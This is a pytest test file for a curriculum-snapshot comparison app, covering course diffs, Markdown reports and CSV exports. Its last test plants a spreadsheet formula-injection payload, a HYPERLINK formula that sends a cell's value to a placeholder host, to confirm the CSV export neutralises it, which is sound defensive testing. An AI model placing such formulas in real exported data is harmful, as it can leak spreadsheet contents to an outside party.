from __future__ import annotations

import pytest
from fastapi.testclient import TestClient
from builders import DEFS, ModelBuilder, curricula_of, ilos_of, make_cell, order_assessments, record_of, values_of
from conftest import write_dump

from app import diff
from app.validation.context import ModelContext


A, B = "20260101T000000Z__programme-100__a", "20270101T000000Z__programme-100__b"


@pytest.fixture
def client(tmp_data):
    from app.main import app
    return TestClient(app, follow_redirects=False)


def _manifest(dump_id: str, year: str) -> dict:
    return {"schema_version": 1, "dump_id": dump_id, "programme_id": "100",
            "label": "synth", "academic_year": year,
            "started_at": f"{dump_id[:4]}-01-01T00:00:00+00:00",
            "finished_at": f"{dump_id[:4]}-01-01T00:00:30+00:00",
            "status": "complete",
            "programme": {"id": "100", "name": "Test Programme"},
            "curricula": [], "counts": {}, "requests": [], "errors": []}


def _course(code="DEMO-01", a_type="Sit-down exam", goal_ilos=("771",)) -> dict:
    b = ModelBuilder()
    b.ilo("771", "ILO-1", "Know")
    b.ilo("772", "ILO-2", "Apply")
    b.goal("99001", "A-1", "Explain", ilos=list(goal_ilos))
    b.course("201", "Course Alpha", goals=["99001"], course_code=code)
    b.assessment("301", "Exam", "201", weight="100", a_type=a_type,
                 goals=["99001"])
    return b.build()


def _pair(model_a: dict, model_b: dict) -> None:
    write_dump(A, model_a, _manifest(A, "2025-2026"))
    write_dump(B, model_b, _manifest(B, "2026-2027"))


def test_a_changed_examination_form_is_a_change(tmp_data):
    _pair(_course(), _course(a_type="Practical task"))
    (row,) = diff.snapshot_pair_diff(A, B)["courses"]
    assert row["status"] == "changed"
    assert "examination form" in diff.to_markdown(diff.course_diff("DEMO-01", A, B))


def test_markdown_diff_shows_a_relinked_goal(tmp_data):
    _pair(_course(), _course(goal_ilos=("772",)))
    md = diff.to_markdown(diff.course_diff("DEMO-01", A, B))
    assert "## Course ILO connections" in md
    assert "| A-1 | changed | ILO-1 | ILO-2 |" in md


def test_markdown_diff_says_when_the_sides_are_reversed(tmp_data):
    _pair(_course(), _course(a_type="Practical task"))
    assert "wrong way round" in diff.to_markdown(diff.course_diff("DEMO-01", B, A))
    assert "wrong way round" not in diff.to_markdown(diff.course_diff("DEMO-01", A, B))


def test_diff_md_defaults_to_the_two_newest_snapshots(client):
    _pair(_course(), _course(a_type="Practical task"))
    r = client.get("/courses/DEMO-01/diff.md")
    assert r.status_code == 200 and "examination form" in r.text


def test_compare_names_a_course_code_used_twice(tmp_data):
    twice = ModelBuilder()
    twice.course("201", "Course Alpha", course_code="DEMO-01")
    twice.course("202", "Course Alpha again", course_code="demo-01")
    _pair(_course(), twice.build())
    pair = diff.snapshot_pair_diff(A, B)
    assert pair["a"]["duplicate_codes"] == []
    assert pair["b"]["duplicate_codes"] == ["DEMO-01"]


def _three_exams(order=("301", "302", "303"), second="30") -> dict:
    b = ModelBuilder()
    b.course("201", "Course Alpha", course_code="DEMO-01")
    b.assessment("301", "Exam", "201", weight="20")
    b.assessment("302", "Exam", "201", weight=second)
    b.assessment("303", "Exam (2)", "201", weight="50")
    model = b.build()
    order_assessments(model, order)
    return model


def test_listing_same_named_assessments_in_another_order_is_no_change(tmp_data):
    _pair(_three_exams(), _three_exams(order=("302", "301", "303")))
    (row,) = diff.snapshot_pair_diff(A, B)["courses"]
    assert row["status"] == "unchanged" and row["changes"] == 0
    assert diff.course_diff("DEMO-01", A, B)["assessments_diff"] == []


def test_same_named_assessments_each_keep_a_label_of_their_own(tmp_data):
    _pair(_three_exams(), _three_exams(second="40"))
    changed = diff.course_diff("DEMO-01", A, B)["assessments_diff"]
    assert [(a["name"], a["status"]) for a in changed] == [("Exam (3)", "changed")]
    model = _three_exams()
    ctx, course = ModelContext(model), record_of(model, "201")
    for side in diff._paired_assessments(ctx, course, ctx, course):
        assert sorted(label for label, _record in side) == [
            "Exam", "Exam (2)", "Exam (3)"]
    alone, nothing = diff._paired_assessments(ctx, course, None, None)
    assert sorted(label for label, _record in alone) == ["Exam", "Exam (2)", "Exam (3)"]
    assert nothing == []


def test_an_empty_cell_on_one_side_only_is_not_an_added_detail(tmp_data):
    newer = _course()
    record_of(newer, "201")["fields"]["workload_description"] = make_cell(
        DEFS["workload_description"][0], "Study-time notes", "long-text")
    _pair(_course(), newer)
    assert diff.snapshot_pair_diff(A, B)["courses"][0]["status"] == "unchanged"
    assert diff.course_diff("DEMO-01", A, B)["added_fields"] == []
    record_of(newer, "201")["fields"]["workload_description"]["value"] = "Ten hours"
    write_dump("20280101T000000Z__programme-100__c", newer,
               _manifest("20280101T000000Z__programme-100__c", "2027-2028"))
    assert diff.course_diff("DEMO-01", A, "20280101T000000Z__programme-100__c")[
        "added_fields"] == ["workload_description"]


def test_capture_times_are_compared_as_moments():
    same_year = {"year": "2026-2027"}
    earlier = {**same_year, "when": "2026-10-01T10:00:00+02:00", "snapshot_id": "a"}
    later = {**same_year, "when": "2026-10-01T09:00:00+00:00", "snapshot_id": "b"}
    assert diff.sides_reversed(earlier, later) is False
    assert diff.sides_reversed(later, earlier) is True
    assert diff._side_labels(earlier, later)[0].endswith("earlier snapshot")


def test_a_whitespace_only_change_is_marked_as_such():
    assert diff._token_pair("5", "5 ")["whitespace_only"] is True
    assert diff._token_pair("5", "6")["whitespace_only"] is False


def test_diff_report_finds_a_course_whose_code_changed_case(tmp_data):
    from app.reports.build import build
    from app.reports.spec import ReportSpec
    _pair(_course(), _course(code="demo-01", a_type="Practical task"))
    for selected in ("DEMO-01", "demo-01"):
        doc = build(ReportSpec(kind="diff", snapshot_a=A, snapshot_b=B,
                               course_codes=(selected,)))
        notes = " ".join(s.note or "" for s in doc.sections)
        assert "not present in either snapshot" not in notes, selected


def test_csv_header_does_not_double_an_ilo_prefix():
    from app.report import _ilo_columns
    b = ModelBuilder()
    b.ilo("771", "BILO-1", "Know")
    b.ilo("772", "3", "Apply")
    assert [c["header"] for c in _ilo_columns(b.build())] == ["BILO-1", "ILO-3"]


def test_csv_ilo_columns_can_be_told_apart():
    from app.report import _ilo_columns
    b = ModelBuilder()
    b.goal("99001", "A-1", "Explain", ilos=["771"])
    b.course("201", "Course Alpha", goals=["99001"], course_code="DEMO-01")
    b.ilo("771", "ILO-1", "Know")
    b.ilo("772", "", "No abbreviation")
    b.ilo("773", "ILO-2", "Apply")
    b.ilo("774", "ILO-1", "Another programme's")
    values_of(ilos_of(b.model)["774"])["curriculum_ref"] = "499"
    curricula_of(b.model)["499"] = {"abbreviation": None, "name": "Other 2026-2027",
                                  "description": "Other Programme"}
    heads = [c["header"] for c in _ilo_columns(b.build())]
    assert heads == ["ILO-1", "ILO-2", "ILO-2 [773]", "ILO-1 (Other Programme)"]


def test_csv_ilo_column_heads_cannot_be_formulas(client):
    b = ModelBuilder()
    b.ilo("771", '=HYPERLINK("http://x.example/?ilo="&B2,"x")', "Know")
    b.course("201", "Course Alpha", course_code="DEMO-01")
    write_dump(A, b.build(), _manifest(A, "2025-2026"))
    for name in ("assessments-per-ilo.csv", "ilo-coverage.csv"):
        head = client.get(f"/dumps/{A}/{name}").text.splitlines()[0]
        assert ",\"'=HYPERLINK" in head, head


